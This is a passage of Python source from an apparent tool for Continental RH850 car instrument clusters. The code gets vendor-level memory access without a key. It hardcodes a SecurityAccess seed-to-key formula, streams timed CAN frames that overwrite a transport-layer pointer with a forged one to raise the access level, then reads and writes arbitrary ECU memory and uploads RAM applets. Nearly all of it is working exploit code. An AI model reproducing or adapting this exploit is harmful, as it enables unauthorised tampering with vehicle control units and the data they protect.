    interface: str = "slcan",
    via_gateway: bool = False,
    gateway_bridge: bool = False,
    gateway_channel: int = 0,
    keep_open: bool = True,
    bus: Any | None = None,
    reporter: OperationReporter = NULL_REPORTER,
) -> Any:
    """Run an FPK_E callback `action(link)` or `action(link, reporter)` that requires vendor level 8."""
    accepts_reporter = False
    try:
        sig = inspect.signature(action)
        pos_params = [
            p
            for p in sig.parameters.values()
            if p.kind in (inspect.Parameter.POSITIONAL_ONLY, inspect.Parameter.POSITIONAL_OR_KEYWORD)
        ]
        has_varargs = any(p.kind == inspect.Parameter.VAR_POSITIONAL for p in sig.parameters.values())
        accepts_reporter = has_varargs or len(pos_params) >= 2
    except (TypeError, ValueError):
        accepts_reporter = False

    with _managed_fpke_session(
        port,
        interface=interface,
        bus=bus,
        keep_open=keep_open and not via_gateway,
        via_gateway=via_gateway,
        gateway_bridge=gateway_bridge,
        gateway_channel=gateway_channel,
        needs_level8=True,
        reporter=reporter,
    ) as (link, _bridged):
        if accepts_reporter:
            return action(link, reporter)
        return action(link)


# ────────────────────────────── Protocol Primitives (Level 8, FD11, 0x23, 0x3D) ──────────────────────────────


def _reenter_session_1060(link: FpkeCanLink) -> None:
    """Re-enter vendor session `10 60` after an `S3` timeout (`NRC 0x7F`), re-authenticating Kombi `FD11 SL 7` if cached."""
    link.request_uds(b"\x10\x03", 0x50, timeout=1.5)
    link.request_uds(b"\x10\x60", 0x50, timeout=1.5)
    if getattr(link, "ecu_kind", "") == "kombi":
        sl7_key = getattr(link, "_kombi_sl7_key", None)
        if isinstance(sl7_key, bytes) and len(sl7_key) == 16:
            with contextlib.suppress(Exception):
                from contitool.can.kombi import kombi_authenticate_fd11

                kombi_authenticate_fd11(link, sl7_key, level=7, allow_virgin_fallback=True)


def fpke_read_memory_0x23(link: FpkeCanLink, address: int, size: int, *, timeout: float = 4.0) -> bytes:
    """Read `size` bytes at `address` via UDS `23 44 <addr:4BE> <size:4BE>`, verifying SID `0x63` and exact length."""
    req = b"\x23\x44" + address.to_bytes(4, "big") + size.to_bytes(4, "big")
    try:
        resp = link.request_uds(req, 0x63, timeout=timeout)
    except UdsNegativeResponse as exc:
        if exc.nrc != 0x7F:
            raise
        try:
            _reenter_session_1060(link)
        except Exception:
            raise exc from None
        resp = link.request_uds(req, 0x63, timeout=timeout)
    data = resp[1:]
    if len(data) != size:
        raise RuntimeError(f"Short UDS 0x23 memory read at 0x{address:08X}: got {len(data)} != {size} bytes")
    return data


def fpke_write_memory_0x3d(link: FpkeCanLink, address: int, data: bytes, *, timeout: float = 6.0) -> None:
    """Write `data` to RAM `address` via UDS `3D 44 <addr:4BE> <len:4BE> <data>`."""
    req = b"\x3d\x44" + address.to_bytes(4, "big") + len(data).to_bytes(4, "big") + bytes(data)
    try:
        link.request_uds(req, 0x7D, timeout=timeout)
    except UdsNegativeResponse as exc:
        if exc.nrc != 0x7F:
            raise
        try:
            _reenter_session_1060(link)
        except Exception:
            raise exc from None
        link.request_uds(req, 0x7D, timeout=timeout)


def fpke_idauth(link: FpkeCanLink, idcode_16b: bytes) -> bytes:
    """Write 16-byte candidate `idcode_16b` to `IDAUTH` (`0xFFA08000`), perform mandatory `SELFID3` dummy read, and return `IDST`."""
    if len(idcode_16b) != 16:
        raise ValueError(f"RH850 IDCODE must be 16 bytes, got {len(idcode_16b)}")
    fpke_write_memory_0x3d(link, IDAUTH_ADDR, idcode_16b)
    fpke_read_memory_0x23(link, IDAUTH_ADDR + 0x0C, 4)  # mandatory dummy read of SELFID3 (0xFFA0800C)
    return fpke_read_memory_0x23(link, IDST_ADDR, 4)


def _resolve_link_profile(link: FpkeCanLink) -> dict[str, Any]:
    """Return the active `FPKE_PROFILES` entry for `link` (defaulting to `'83a'`)."""
    prof = fpke_get_profile(getattr(link, "sw_profile", None) or "83a")
    resolved = getattr(link, "_resolved_saved_return", None)
    if resolved is not None and resolved[0] == prof["name"]:
        return {**prof, "saved_return": int(resolved[1])}
    return prof


def _probe_link_sw_profile(link: FpkeCanLink, *, force: bool = False) -> str:
    """Detect `link.sw_profile` via UDS `22 F189` / `22 F187`, falling back to backup-inferred `_fallback_sw_profile` if DIDs were erased."""
    explicit = getattr(link, "_explicit_sw_profile", None)
    if explicit in FPKE_PROFILES:
        link.sw_profile = str(explicit)
        return str(explicit)
    cur = getattr(link, "sw_profile", None)
    if not force and cur in FPKE_PROFILES:
        return str(cur)
    detected = _read_sw_profile(link)
    fallback = getattr(link, "_fallback_sw_profile", None)
    # If F189 (actual SW version) is missing on the live cluster, a PN-only heuristic (e.g. 83A920800B -> 4320 vs 4192)
    # is ambiguous — prefer the exact SW profile inferred from the backup DataFlash when available.
    if not getattr(link, "_last_ident_sw", "") and fallback in FPKE_PROFILES:
        if fallback != cur:
            link._stack_profile_verified = False
            link._resolved_saved_return = None
        link.sw_profile = str(fallback)
        return str(fallback)
    if detected:
        if detected != cur:
            link._stack_profile_verified = False
            link._resolved_saved_return = None
        link.sw_profile = detected
        return detected
    if fallback in FPKE_PROFILES:
        if fallback != cur:
            link._stack_profile_verified = False
            link._resolved_saved_return = None
        link.sw_profile = str(fallback)
        return str(fallback)
    if not force and cur in FPKE_PROFILES:
        return str(cur)
    link.sw_profile = "83a"
    return "83a"


def _read_sw_profile(link: FpkeCanLink) -> str | None:
    """The profile the cluster reports itself in UDS `22 F189` / `22 F187`, or None when neither is present."""
    f189_str = ""
    f187_str = ""
    with contextlib.suppress(Exception):
        r89 = link.request_uds(b"\x22\xf1\x89", 0x62, timeout=0.8)
        f189_str = r89[3:].decode("latin1", errors="ignore").strip("\x00\xff ")
    with contextlib.suppress(Exception):
        r87 = link.request_uds(b"\x22\xf1\x87", 0x62, timeout=0.8)
        f187_str = r87[3:].decode("latin1", errors="ignore").strip("\x00\xff ")
    if f189_str and not any(ch.isalnum() for ch in f189_str):
        f189_str = ""
    if f187_str and not any(ch.isalnum() for ch in f187_str):
        f187_str = ""
    if f189_str or f187_str:
        link._last_ident_sw = f189_str
        link._last_ident_pn = f187_str
        return fpke_detect_sw_profile(f189=f189_str, f187=f187_str)
    return None


def _check_fpke_link_support(
    link: FpkeCanLink,
    *,
    ident: list[dict[str, str]] | None = None,
    reporter: OperationReporter = NULL_REPORTER,
) -> dict[str, Any]:
    """Check whether the connected FPK_E `(PN + SW)` is officially verified and log a non-blocking warning if not."""
    if ident:
        sup = fpke_support_info(ident)
    else:
        if not getattr(link, "_last_ident_sw", "") and not getattr(link, "_last_ident_pn", ""):
            with contextlib.suppress(Exception):
                _read_sw_profile(link)
        last_sw = getattr(link, "_last_ident_sw", "")
        last_pn = getattr(link, "_last_ident_pn", "")
        sup = fpke_support_info(f189=last_sw, f187=last_pn)
        if not sup["verified"] and (last_sw or last_pn):
            extra_ident: list[dict[str, str]] = [
                {"did": "F189", "value": last_sw},
                {"did": "F187", "value": last_pn},
            ]
            for did_hex, did_cmd in (("F197", b"\x22\xf1\x97"), ("F17C", b"\x22\xf1\x7c"), ("F19E", b"\x22\xf1\x9e")):
                with contextlib.suppress(Exception):
                    r_did = link.request_uds(did_cmd, 0x62, timeout=0.6)
                    val_str = r_did[3:].decode("latin1", errors="ignore").strip("\x00 ")
                    if val_str:
                        extra_ident.append({"did": did_hex, "value": val_str})
            if len(extra_ident) > 2:
                sup = fpke_support_info(extra_ident, f189=last_sw, f187=last_pn)
    if sup["warning"] and not getattr(link, "_support_warned", False):
        link._support_warned = True
        reporter.warning(sup["warning"])
    return sup


def _scan_live_saved_return(link: FpkeCanLink, prof: dict[str, Any]) -> int | None:
    """Scan the live stack window for a unique 4-byte-aligned `caller_return` word."""
    exp = int(prof["caller_return"]).to_bytes(4, "little")
    matches: list[int] = []
    for base in range(FPKE_STACK_SCAN_START, FPKE_STACK_SCAN_END, FPKE_STACK_SCAN_CHUNK):
        chunk_len = min(FPKE_STACK_SCAN_CHUNK, FPKE_STACK_SCAN_END - base)
        chunk = b""
        with contextlib.suppress(Exception):
            chunk = fpke_read_memory_0x23(link, base, chunk_len, timeout=1.0)
        for off in range(0, len(chunk) - 3, 4):
            if chunk[off : off + 4] == exp:
                matches.append(base + off)
    if len(matches) != 1:
        return None
    hit = matches[0]
    confirm = b""
    with contextlib.suppress(Exception):
        confirm = fpke_read_memory_0x23(link, hit, 4, timeout=1.0)
    if confirm != exp:
        return None
    link._resolved_saved_return = (str(prof["name"]), hit)
    return hit


def _refine_link_profile_from_stack(link: FpkeCanLink, *, force: bool = False) -> dict[str, Any]:
    """Refine `link.sw_profile` (`'83a'`, `'5400'`, `'4320'`, `'1703'`, `'1711'`, `'1651'`, `'0640'`, `'0510'`) from the live `0x23`/`0x3D` stack return word."""
    cur = getattr(link, "sw_profile", None)
    if not force and getattr(link, "_stack_profile_verified", False) and cur in FPKE_PROFILES:
        return _resolve_link_profile(link)
    if force:
        link._resolved_saved_return = None
    by_saved_ret: dict[int, list[tuple[str, bytes]]] = {}
    for p_name, p_dict in FPKE_PROFILES.items():
        s_addr = int(p_dict["saved_return"])
        c_bytes = int(p_dict["caller_return"]).to_bytes(4, "little")
        by_saved_ret.setdefault(s_addr, []).append((p_name, c_bytes))

    probe_addrs: list[int] = []
    if cur in FPKE_PROFILES:
        probe_addrs.append(int(FPKE_PROFILES[cur]["saved_return"]))
    for s_addr in by_saved_ret:
        if s_addr not in probe_addrs:
            probe_addrs.append(s_addr)

    for s_addr in probe_addrs:
        with contextlib.suppress(Exception):
            ret_word = fpke_read_memory_0x23(link, s_addr, 4, timeout=1.0)
            matching = [p_name for p_name, c_bytes in by_saved_ret[s_addr] if ret_word == c_bytes]
            if matching:
                link.sw_profile = str(cur) if cur in matching else matching[0]
                link._resolved_saved_return = None
                link._stack_profile_verified = True
                return _resolve_link_profile(link)
    if _scan_live_saved_return(link, _resolve_link_profile(link)) is not None:
        link._stack_profile_verified = True
        return _resolve_link_profile(link)
    return _resolve_link_profile(link)


def fpke_verify_level8_control(link: FpkeCanLink) -> bytes:
    """Enter `10 03 -> 10 60` and verify `CFlash[0:16]` starts with `80 07 F0 10`."""
    link.request_uds(b"\x10\x03", 0x50, timeout=2.0)
    link.request_uds(b"\x10\x60", 0x50, timeout=2.0)
    cflash_16 = fpke_read_memory_0x23(link, FPKE_CFLASH_ADDR, 16)
    if cflash_16[:4] != FPKE_CFLASH_CONTROL_PREFIX:
        link.level8_active = False
        raise RuntimeError(
            tr(
                f"Уровень доступа поставщика 8 не установлен: контрольное чтение CFlash вернуло {cflash_16.hex()} "
                "(ожидался префикс 80 07 F0 10).",
                f"Vendor level 8 was not established: CFlash control read returned {cflash_16.hex()} "
                "(expected prefix 80 07 F0 10).",
            )
        )
    link.level8_active = True
    _refine_link_profile_from_stack(link, force=True)
    return cflash_16


def fpke_check_level8(link: FpkeCanLink, *, timeout: float = 0.8) -> bytes | None:
    """Probe whether vendor level 8 is already active in the current session (`10 03 -> 10 60 -> 23 44 00000000 00000010`)."""
    try:
        link.request_uds(b"\x10\x03", 0x50, timeout=timeout)
        if getattr(link, "sw_profile", None) is None:
            _probe_link_sw_profile(link)
        link.request_uds(b"\x10\x60", 0x50, timeout=timeout)
        cflash_16 = fpke_read_memory_0x23(link, FPKE_CFLASH_ADDR, 16, timeout=timeout)
        if cflash_16[:4] == FPKE_CFLASH_CONTROL_PREFIX:
            link.level8_active = True
            _refine_link_profile_from_stack(link)
            return cflash_16
    except Exception:
        pass
    link.level8_active = False
    return None


def fpke_ensure_level8(
    link: FpkeCanLink,
    *,
    frame_delay: float = FPKE_DEFAULT_FRAME_DELAY,
    wake_seconds: float = 4.0,
    post_exploit_sleep: float = 1.0,
    reporter: OperationReporter = NULL_REPORTER,
) -> dict[str, Any]:
    """Check if vendor level 8 is already active on `link`; if not, establish vendor level 8 over CAN."""
    verify_fpke_self_tests()
    link.start_keepalive()
    cflash_16 = fpke_check_level8(link)
    if cflash_16 is not None:
        prof = _resolve_link_profile(link)
        reporter.can_log(
            tr(
                f"Уровень доступа 8 уже активен в открытой сессии (CFlash[0:16] = {cflash_16[:4].hex(' ').upper()} …)",
                f"Vendor level 8 is already active in the open session (CFlash[0:16] = {cflash_16[:4].hex(' ').upper()} …)",
            )
        )
        reporter.info(tr("Уровень доступа 8 подтверждён в открытой сессии", "Vendor level 8 confirmed in open session"))
        return {
            "sw_profile": prof["name"],
            "vendor_level": FPKE_REQUIRED_LEVEL,
            "reused_session": True,
            "stream_elapsed_s": 0.0,
            "cflash_first_16": cflash_16.hex(),
        }
    return fpke_establish_level8(
        link,
        frame_delay=frame_delay,
        wake_seconds=wake_seconds,
        post_exploit_sleep=post_exploit_sleep,
        reporter=reporter,
    )


def fpke_establish_level8(
    link: FpkeCanLink,
    *,
    frame_delay: float = FPKE_DEFAULT_FRAME_DELAY,
    wake_seconds: float = 4.0,
    post_exploit_sleep: float = 1.0,
    reporter: OperationReporter = NULL_REPORTER,
) -> dict[str, Any]:
    """Execute the complete keyless CAN sequence to establish vendor level 8 on FPK_E (SW 83A, 1703, or 1711).

    1. Starts keepalive (`0x3C0`, `0x663`, `0x585`, `0x3BE`) and wakes the cluster for `wake_seconds` (4 s).
    2. `10 03` -> auto-detects `sw_profile` (`83a` vs `1703`/`1711`) -> `27 03` -> `27 04 <(BE32(seed) + 0xB80B) mod 2^32>` -> `2E F198 01..06` -> `2E 0514 01` -> `3E 00`.
    3. Sends 3 EC arming frames on `0x1BFCA2EC` (100 ms apart) and waits for `0x1BFCA2EE = 14 02`.
    4. Stops keepalive and transmits paced frames (`0.35 ms`/frame):
       `ED[0..pointer_frame-1]` + `17FA0E14 FF` + `ED[pointer_frame]` (`forged_ptr`) + `17FA0E14 CF` (`[level_addr] = 8`).
    5. Waits `post_exploit_sleep` (1 s), restarts keepalive, enters `10 03 -> 10 60`, and verifies `CFlash[0:16]`.
    """
    verify_fpke_self_tests()
    link.start_keepalive()
    if wake_seconds > 0:
        reporter.can_log(
            tr(
                f"Имитация сети CAN (NM 1B000010 + 3C0/663/585/3BE) и пробуждение панели приборов ({wake_seconds:.1f} с)…",
                f"Starting CAN network keepalive (NM 1B000010 + 3C0/663/585/3BE) and waking cluster ({wake_seconds:.1f} s)…",
            )
        )
        end_wake = time.monotonic() + wake_seconds
        while time.monotonic() < end_wake:
            reporter.check_cancelled()
            time.sleep(min(0.1, max(0.01, end_wake - time.monotonic())))

    reporter.can_log(tr("UDS 10 03 + SecurityAccess 27 03/04 (+0xB80B) + DID 0514 arming", "UDS 10 03 + SecurityAccess 27 03/04 (+0xB80B) + DID 0514 arming"))
    try:
        link.request_uds(b"\x10\x03", 0x50, timeout=2.0)
    except TimeoutError:
        if wake_seconds <= 0 or link.via_gateway:
            raise
        # Solo bench clusters can still be waking from CAN sleep after a slow J533 bridge upload (#191, #222).
        for _ in range(3):
            with contextlib.suppress(Exception):
                link.send_frame(FPKE_NM_WAKE_ID, FPKE_NM_WAKE_DATA, extended=True)
                link.send_kl15_frame(kl15=True)
            time.sleep(0.05)
        time.sleep(0.5)
        link.request_uds(b"\x10\x03", 0x50, timeout=2.0)
    link._stack_profile_verified = False
    if link.gateway_burst is not None:
        # The gateway holds the stream for one profile: if the cluster still reports DIDs, verify they agree
        want = str(link.gateway_burst_profile).upper()
        live = _read_sw_profile(link)
        explicit_prof = getattr(link, "_explicit_sw_profile", None)
        if live is not None and live != link.gateway_burst_profile and explicit_prof != link.gateway_burst_profile:
            raise RuntimeError(
                tr(
                    f"Поток уровня 8 не отправлен: шлюз J533 загружен потоком для ПО панели {want}, а панель "
                    f"сейчас отвечает на UDS 22 F189 / F187: {live.upper()}. "
                    "Повторите операцию.",
                    f"The level-8 stream was not sent: the J533 gateway holds the stream for cluster software "
                    f"{want}, but the cluster now answers UDS 22 F189 / F187 with: "
                    f"{live.upper()}. Retry the operation.",
                )
            )
    elif getattr(link, "_explicit_sw_profile", None) is None:
        _probe_link_sw_profile(link, force=True)
    sup = _check_fpke_link_support(link, reporter=reporter)
    if sup.get("non_continental"):
        raise RuntimeError(
            str(
                sup.get("warning")
                or tr(
                    "Подключена приборная панель стороннего производителя (Bosch / Magneti Marelli / Visteon / JCI). "
                    "Модуль FPK_E поддерживает только приборные панели Continental RH850.",
                    "Connected instrument cluster is not a Continental unit (Bosch / Magneti Marelli / Visteon / JCI). "
                    "The FPK_E module only supports Continental RH850 instrument clusters.",
                )
            )
        )
    prof = _resolve_link_profile(link)
    prof_name = str(prof["name"])
    ptr_frame = int(prof["pointer_frame"])
    total_burst_frames = ptr_frame + 3

    try:
        seed_resp = link.request_uds(b"\x27\x03", 0x67, timeout=2.0)
    except UdsNegativeResponse as exc:
        if exc.nrc in (0x11, 0x12, 0x7F):
            pn_lbl = getattr(link, "_last_ident_pn", "") or "17"
            sw_lbl = getattr(link, "_last_ident_sw", "")
            unit_lbl = f"{pn_lbl} (SW {sw_lbl})" if sw_lbl else pn_lbl
            raise RuntimeError(
                tr(
                    f"Приборная панель {unit_lbl} отклонила UDS SecurityAccess 27 03 (7F 27 {exc.nrc:02X}) "
                    "и не поддерживает протокол разблокировки памяти Continental FPK_E Level 8 (27 03/04 + DID 0514).",
                    f"Instrument cluster {unit_lbl} rejected UDS SecurityAccess 27 03 (7F 27 {exc.nrc:02X}) "
                    "and does not support the Continental FPK_E Level 8 memory unlock protocol (27 03/04 + DID 0514).",
                )
            ) from exc
        raise
    if len(seed_resp) != 6:
        raise RuntimeError(f"Unexpected SecurityAccess 27 03 response: {seed_resp.hex()}")
    seed_int = int.from_bytes(seed_resp[2:6], "big")
    if seed_int != 0:
        key_bytes = ((seed_int + 0xB80B) & 0xFFFFFFFF).to_bytes(4, "big")
        link.request_uds(b"\x27\x04" + key_bytes, 0x67, timeout=2.0)
    link.request_uds(bytes.fromhex("2ef198010203040506"), 0x6E, timeout=2.0)
    armed = False
    for arm_attempt in range(2):
        if arm_attempt > 0:
            with contextlib.suppress(Exception):
                link.send_frame(FPKE_ARM_ID, b"\x06\x00\x00\x00\x00\x00\x00\x00", extended=True)
                time.sleep(0.05)
                link.request_uds(b"\x10\x03", 0x50, timeout=2.0)
                s_retry = link.request_uds(b"\x27\x03", 0x67, timeout=2.0)
                if len(s_retry) == 6:
                    s_val = int.from_bytes(s_retry[2:6], "big")
                    if s_val != 0:
                        k_val = ((s_val + 0xB80B) & 0xFFFFFFFF).to_bytes(4, "big")
                        link.request_uds(b"\x27\x04" + k_val, 0x67, timeout=2.0)
        link.request_uds(bytes.fromhex("2e051401"), 0x6E, timeout=4.0, allow_pending=True)
        link.request_uds(b"\x3e\x00", 0x7E, timeout=2.0)

        link.drain_rx(quick=True)
        for idx, payload in enumerate(FPKE_ARM_FRAMES):
            link.send_frame(FPKE_ARM_ID, payload, extended=True)
            if idx + 1 < len(FPKE_ARM_FRAMES):
                time.sleep(0.1)

        arm_deadline = time.monotonic() + 2.0
        while time.monotonic() < arm_deadline:
            rem = arm_deadline - time.monotonic()
            try:
                msg = link.receive_frame(FPKE_ARM_RESPONSE_ID, extended=True, timeout=rem)
            except TimeoutError:
                break
            raw = bytes(msg.data)
            if raw[:2] == b"\x14\x02":
                armed = True
                break
            if raw[:2] in (b"\x14\xed", b"\x14\xee", b"\x14\xef"):
                pn_lbl = getattr(link, "_last_ident_pn", "") or ""
                sw_lbl = getattr(link, "_last_ident_sw", "") or ""
                unit_lbl_ru = (
                    f"{pn_lbl} (ПО {sw_lbl})"
                    if (pn_lbl and sw_lbl)
                    else (pn_lbl or (f"ПО {sw_lbl}" if sw_lbl else "17"))
                )
                unit_lbl_en = (
                    f"{pn_lbl} (SW {sw_lbl})"
                    if (pn_lbl and sw_lbl)
                    else (pn_lbl or (f"SW {sw_lbl}" if sw_lbl else "17"))
                )
                code_hex = raw[:2].hex(" ").upper()
                raw_hex = raw.hex(" ").upper()
                raise RuntimeError(
                    tr(
                        f"Приборная панель {unit_lbl_ru} отклонила EC arming на 0x1BFCA2EE ({code_hex}: {raw_hex}). "
                        "Это не проблема питания или шины CAN — данная платформа приборной панели (например, "
                        "AID Gen1 12\" или аналоговая панель MQBA0) не поддерживает протокол доступа Continental FPK_E Level 8.",
                        f"Instrument cluster {unit_lbl_en} actively rejected EC arming on 0x1BFCA2EE ({code_hex}: {raw_hex}). "
                        "This is NOT a wiring or power fault — this cluster platform (e.g. Gen1 12\" AID or analog MQBA0) "
                        "does not support the Continental FPK_E Level 8 access protocol.",
                    )
                )
        if armed:
            break
    if not armed:
        raise RuntimeError(
            tr(
                "Не получен ответ готовности EC arming (0x1BFCA2EE = 14 02). Проверьте питание панели приборов и шину CAN.",
                "EC arming readiness (0x1BFCA2EE = 14 02) was not received. Check cluster power and CAN bus.",
            )
        )
    reporter.can_log(
        tr(
            f"EC arming подтверждён (0x1BFCA2EE = 14 02, профиль {prof_name.upper()}) — отправка {total_burst_frames} кадров потока…",
            f"EC arming confirmed (0x1BFCA2EE = 14 02, profile {prof_name.upper()}) — sending {total_burst_frames}-frame stream…",
        )
    )

    frames = fpke_level8_frames(prof_name)
    link.stop_keepalive()
    t_start = time.monotonic()
    if link.gateway_burst is not None:
        link.gateway_burst(frames)  # the J533 bridge sends them itself: a VAS 6154 cannot keep this pace
    else:
        next_frame = time.perf_counter()
        n_frames = len(frames)
        for idx, (arb_id, frame_bytes) in enumerate(frames):
            link.send_frame(arb_id, frame_bytes, extended=True)
            if frame_delay > 0:
                # Enforce a 1.2 ms minimum gap around the final 4 CanTp pointer-overwrite frames (FF, ED[ptr], CF)
                # and clamp accumulated USB lag so the pointer overwrite is never blasted back-to-back at 0 ms gap.
                step_delay = max(frame_delay, 0.0012) if idx >= n_frames - 4 else frame_delay
                now = time.perf_counter()
                if now - next_frame > step_delay * 2:
                    next_frame = now
                next_frame += step_delay
                delay = next_frame - now
                if delay > 0:
                    time.sleep(delay)
    stream_elapsed = round(time.monotonic() - t_start, 3)

    if post_exploit_sleep > 0:
        time.sleep(post_exploit_sleep)
    while True:
        try:
            post_msg = link.receive_frame(FPKE_ARM_RESPONSE_ID, extended=True, timeout=0.02)
        except TimeoutError:
            break
        post_raw = bytes(post_msg.data)
        if post_raw[:2] in (b"\x14\xed", b"\x14\xee", b"\x14\xef"):
            with contextlib.suppress(Exception):
                link.send_frame(FPKE_ARM_ID, bytes.fromhex("0600000000000000"), extended=True)
            pn_lbl = getattr(link, "_last_ident_pn", "") or "17"
            sw_lbl = getattr(link, "_last_ident_sw", "") or ""
            unit_ru = f"{pn_lbl} (ПО {sw_lbl})" if sw_lbl else pn_lbl
            unit_en = f"{pn_lbl} (SW {sw_lbl})" if sw_lbl else pn_lbl
            code_hex = post_raw[:2].hex(" ").upper()
            raise RuntimeError(
                tr(
                    f"Приборная панель {unit_ru} отклонила поток данных на 0x1BFCA2EE ({code_hex}: {post_raw.hex(' ').upper()}). "
                    "Возможна потеря кадров адаптером CAN или несовместимая ревизия ПО.",
                    f"Instrument cluster {unit_en} rejected the frame stream on 0x1BFCA2EE ({code_hex}: {post_raw.hex(' ').upper()}). "
                    "Possible CAN adapter frame loss or incompatible firmware revision.",
                )
            )
    link.start_keepalive()

    try:
        cflash_control = fpke_verify_level8_control(link)
    except Exception as exc:
        with contextlib.suppress(Exception):
            link.send_frame(FPKE_ARM_ID, bytes.fromhex("0600000000000000"), extended=True)
        with contextlib.suppress(Exception):
            link.request_uds(b"\x11\x01", 0x51, timeout=0.6)
        with contextlib.suppress(Exception):
            link.request_uds(b"\x11\x03", 0x51, timeout=0.6)
        if isinstance(exc, UdsNegativeResponse) and exc.sid == 0x23 and exc.nrc == 0x33:
            pn_lbl = getattr(link, "_last_ident_pn", "") or "17"
            sw_lbl = getattr(link, "_last_ident_sw", "") or ""
            unit_ru = f"{pn_lbl} (ПО {sw_lbl})" if sw_lbl else pn_lbl
            unit_en = f"{pn_lbl} (SW {sw_lbl})" if sw_lbl else pn_lbl
            raise RuntimeError(
                tr(
                    f"Чтение памяти 0x23 отклонено панелью {unit_ru} (7F 23 33, профиль {prof_name.upper()}): "
                    "данная версия ПО ещё не добавлена в таблицу профилей FPK_E либо часть кадров потока была потеряна на шине CAN.",
                    f"Memory read 0x23 was refused by cluster {unit_en} (7F 23 33, profile {prof_name.upper()}): "
                    "this firmware revision is not yet in the FPK_E profile table, or frames were dropped on the CAN bus.",
                )
            ) from exc
        raise
    prof = _resolve_link_profile(link)
    reporter.can_log(
        tr(
            f"Vendor level 8 установлен за {stream_elapsed:.3f} с (CFlash[0:16] = {cflash_control[:4].hex(' ').upper()} …)",
            f"Vendor level 8 established in {stream_elapsed:.3f} s (CFlash[0:16] = {cflash_control[:4].hex(' ').upper()} …)",
        )
    )
    reporter.info(tr("Сессия чтения по CAN открыта", "CAN read session established"))
    return {
        "sw_profile": prof["name"],
        "block_buffer": f"0x{prof['block_buffer']:08X}",
        "cantp_channel": prof["cantp_channel"],
        "cantp_pointer": f"0x{prof['cantp_ptr']:08X}",
        "pointer_frame": prof["pointer_frame"],
        "forged_pointer": f"0x{prof['forged_ptr']:08X}",
        "level_address": f"0x{prof['level_address']:08X}",
        "vendor_level": FPKE_REQUIRED_LEVEL,
        "template_sha256": prof["template_sha256"],
        "stream_elapsed_s": stream_elapsed,
        "cflash_first_16": cflash_control.hex(),
    }


def fpke_authenticate_fd11(
    link: FpkeCanLink,
    key_16b: bytes,
    *,
    expected_id_hex: str | None = None,
    reporter: OperationReporter = NULL_REPORTER,
) -> str:
    """Authenticate vendor level 6 via standard `2E FD11 03 / 04 / 06` using a known 16-byte AES-128 key."""
    if len(key_16b) != 16:
        raise ValueError("FD11 key must contain exactly 16 bytes")
    t16 = bytes(range(16))
    t8 = bytes(range(0x10, 0x18))
    link.request_uds(b"\x10\x60", 0x50, timeout=4.0)
    challenge = link.request_uds(b"\x2e\xfd\x11\x03" + t16 + t8 + b"\x06", 0x6E, timeout=4.0)
    if len(challenge) != 26 or challenge[:3] != b"\x6e\xfd\x11":
        raise RuntimeError(f"Unexpected FD11 challenge response: {challenge.hex()}")
    identifier = challenge[11:26].hex()
    if expected_id_hex is not None and identifier.lower() != expected_id_hex.lower():
        raise RuntimeError(f"FD11 challenge identifier mismatch: {identifier} != {expected_id_hex}")
    proof = build_fd11_proof(challenge, key_16b, t16=t16, t8=t8)
    resp04 = link.request_uds(b"\x2e\xfd\x11\x04" + proof, 0x6E, timeout=4.0)
    if resp04 != b"\x6e\xfd\x11":
        raise RuntimeError(f"FD11 04 rejected: {resp04.hex()}")
    resp06 = link.request_uds(b"\x2e\xfd\x11\x06", 0x6E, timeout=4.0)
    if len(resp06) == 39 and resp06[:3] == b"\x6e\xfd\x11":
        crc_calc = struct.pack("<I", zlib.crc32(resp06[3:-4]) & 0xFFFFFFFF)
        if crc_calc != resp06[-4:]:
            raise RuntimeError("FD11 06 response CRC-32 mismatch")
    elif resp06 != b"\x6e\xfd\x11":
        raise RuntimeError(f"FD11 06 rejected: {resp06.hex()}")
    reporter.success(tr("Штатная авторизация FD11 (vendor level 6) подтверждена", "Standard FD11 authentication (vendor level 6) confirmed"))
    return identifier


# ────────────────────────────── Memory Readers (Fast Stream + UDS 0x23 / Applet Fallback) ──────────────────────────────


@contextlib.contextmanager
def _applet_ram_guard(
    link: FpkeCanLink,
    payload: bytes,
    *,
    param_size: int = 4,
    save_result: bool = True,
    check_bfaselr: bool = False,
    payload_factory: Callable[[dict[str, Any]], bytes] | None = None,
) -> Iterator[dict[str, Any]]:
    """Save SX RAM (`applet_entry`, `source_param`, `result_addr`), upload `payload`, and guarantee RAM restoration."""
    prof = _resolve_link_profile(link)
    orig_prof_name = str(prof["name"])
    app_entry = int(prof["applet_entry"])
    src_param = int(prof["source_param"])
    res_addr = int(prof["result_addr"])
    mark_addr = int(prof["marker_addr"])
    saved_ret_addr = int(prof["saved_return"])
    exp_caller_ret = int(prof["caller_return"]).to_bytes(4, "little")

    saved_return = fpke_read_memory_0x23(link, saved_ret_addr, 4)
    if saved_return != exp_caller_ret:
        prof = _refine_link_profile_from_stack(link, force=True)
        saved_ret_addr = int(prof["saved_return"])
        exp_caller_ret = int(prof["caller_return"]).to_bytes(4, "little")
        saved_return = fpke_read_memory_0x23(link, saved_ret_addr, 4)
    if saved_return != exp_caller_ret and _scan_live_saved_return(link, prof) is not None:
        prof = _resolve_link_profile(link)
        saved_ret_addr = int(prof["saved_return"])
        saved_return = exp_caller_ret
    if saved_return != exp_caller_ret:
        raise RuntimeError(
            f"Unexpected saved return at 0x{saved_ret_addr:08X}: {saved_return.hex()} "
            f"(expected {exp_caller_ret.hex()})"
        )
    if str(prof["name"]) != orig_prof_name:
        if payload_factory is None:
            raise RuntimeError(
                f"Applet payload was built for profile {orig_prof_name}, but live stack matched {prof['name']}"
            )
        payload = payload_factory(prof)
        app_entry = int(prof["applet_entry"])
        src_param = int(prof["source_param"])
        res_addr = int(prof["result_addr"])
        mark_addr = int(prof["marker_addr"])

    orig_entry = fpke_read_memory_0x23(link, app_entry, len(payload))
    orig_param = fpke_read_memory_0x23(link, src_param, param_size)
    orig_result = (
        fpke_read_memory_0x23(link, res_addr, FPKE_RESULT_SIZE)
        if save_result
        else fpke_read_memory_0x23(link, mark_addr, 32)
    )
    if check_bfaselr:
        init_bfaselr = fpke_read_memory_0x23(link, BFASELR_ADDR, 1)
        if init_bfaselr != b"\x00":
            raise RuntimeError(f"Unexpected initial BFASELR: {init_bfaselr.hex()}")

    fpke_write_memory_0x3d(link, app_entry, payload)
    state: dict[str, Any] = {"ram_restored": False, "payload": payload}
    try:
        yield state
    finally:
        with contextlib.suppress(Exception):
            fpke_write_memory_0x3d(link, app_entry, orig_entry)
            fpke_write_memory_0x3d(link, src_param, orig_param)
            if save_result:
                fpke_write_memory_0x3d(link, res_addr, orig_result)
            else:
                fpke_write_memory_0x3d(link, mark_addr, orig_result)
